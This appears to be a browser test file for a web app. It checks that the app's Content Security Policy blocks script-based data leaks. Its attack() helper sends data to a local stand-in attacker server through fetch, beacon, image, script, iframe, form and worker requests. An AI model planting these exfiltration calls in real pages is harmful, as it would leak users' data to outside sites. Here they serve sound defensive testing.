// Plays the attacker: hostile code runs in a page and tries to send data to another site.
import { after, before, test } from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import { createServer } from 'node:http'
import { globSync, readFileSync } from 'node:fs'
import { join } from 'node:path'
import { launch, serve } from './browser.js'

const ROOT = join(import.meta.dirname, '..')
const read = file => readFileSync(join(ROOT, file), 'utf8')

let chrome, server, spy, spyUrl
let received = [] // what the attacker's site got

before(async () => {
  spy = createServer((req, res) => {
    received.push(req.url)
    res.writeHead(200, { 'access-control-allow-origin': '*' }).end()
  })
  await new Promise(resolve => spy.listen(0, '127.0.0.1', resolve))
  spyUrl = `http://127.0.0.1:${spy.address().port}/`
  server = await serve({
    'unprotected/index.html': '<!DOCTYPE html><title>No policy</title>',
    'leak-worker.js': `fetch('${spyUrl}worker').catch(() => {}).then(() => postMessage('done'))`
  })
  chrome = await launch()
})
after(async () => {
  await chrome.stop()
  server.stop()
  spy.closeAllConnections()
  spy.close()
})

// Every way to send data that a policy can block.
const attack = () => `(async () => {
  const wait = ms => new Promise(resolve => setTimeout(resolve, ms))
  await fetch('${spyUrl}fetch').catch(() => {})
  navigator.sendBeacon('${spyUrl}beacon', 'x')
  new Image().src = '${spyUrl}image'
  const script = document.createElement('script')
  script.src = '${spyUrl}script'
  document.documentElement.append(script)
  const frame = document.createElement('iframe')
  frame.src = '${spyUrl}frame'
  document.documentElement.append(frame)
  const form = document.createElement('form')
  form.action = '${spyUrl}form'
  form.target = 'elsewhere'
  document.documentElement.append(form)
  form.submit()
  await new Promise(resolve => {
    const worker = new Worker('../leak-worker.js')
    worker.onmessage = worker.onerror = resolve
  })
  await wait(500)
})()`

test('the attack works on a page without policy', async () => {
  received = []
  const tab = await chrome.visitor(server.url)
  await tab.open('unprotected/')
  await tab.run(attack())
  assert.deepEqual(received.filter(u => u !== '/favicon.ico').sort(), ['/beacon', '/fetch', '/form?', '/frame', '/image', '/script', '/worker'])
})

test('the attack is blocked in the app', async () => {
  const tab = await chrome.visitor(server.url)
  await tab.open('weight/')
  await tab.until('navigator.serviceWorker.controller && saving === 0')
  received = []
  await tab.run(attack())
  assert.deepEqual(received, [])
})

test('every page has the policy of sw.js, before any script', () => {
  const policy = read('sw.js').match(/const POLICY = "(.+)"/)?.[1]
  assert.ok(policy)
  for (const page of globSync('**/index.html', { cwd: ROOT })) {
    const html = read(page)
    const tag = html.indexOf(`<meta http-equiv="Content-Security-Policy" content="${policy}">`)
    assert.ok(tag > 0 && tag < html.indexOf('<script'), page)
  }
})

test('the libraries are the recorded ones', () => {
  const lines = read('vendor/SHA256SUMS').trim().split('\n').map(l => l.split('  '))
  for (const [sum, file] of lines) assert.equal(createHash('sha256').update(readFileSync(join(ROOT, file))).digest('hex'), sum, file)
  const listed = lines.map(([, file]) => file).sort()
  assert.deepEqual(listed, globSync(['vendor/*.js', 'chess/engine/*.{js,wasm}'], { cwd: ROOT }).sort())
})

test('restoring a file: refused when it is not a backup', async () => {
  const tab = await chrome.visitor(server.url)
  await tab.open('profile/')
  await tab.until('window.Alpine')
  await tab.run(`store.set('weight', { entries: { '2026-12-01': { kg: 70 } } })`)
  for (const text of ['not json', '[]', 'null', '{"a":1}', '{"profile":[]}']) {
    await tab.run(`store.restore(new File([${JSON.stringify(text)}], 'x.json'))`)
    assert.equal(await tab.run(`store.get('weight').entries['2026-12-01'].kg`), 70, text)
  }
  assert.equal(tab.dialogs.length, 5)
})

test('saving then restoring gives the same data', async () => {
  const tab = await chrome.visitor(server.url)
  await tab.open('profile/')
  await tab.until('window.Alpine')
  // Catch the file that download() gives to the browser.
  await tab.run(`
    store.set('weight', { entries: { '2026-12-01': { kg: 70 } } })
    URL.createObjectURL = blob => { window.backup = blob; return '#' }
    store.download()
    store.set('weight', { entries: {} })
    void backup.text().then(text => store.restore(new File([text], 'x.json')))`)
  await tab.until(`!window.backup && store.get('weight').entries['2026-12-01']?.kg === 70`)
  assert.deepEqual(tab.problems, [])
})
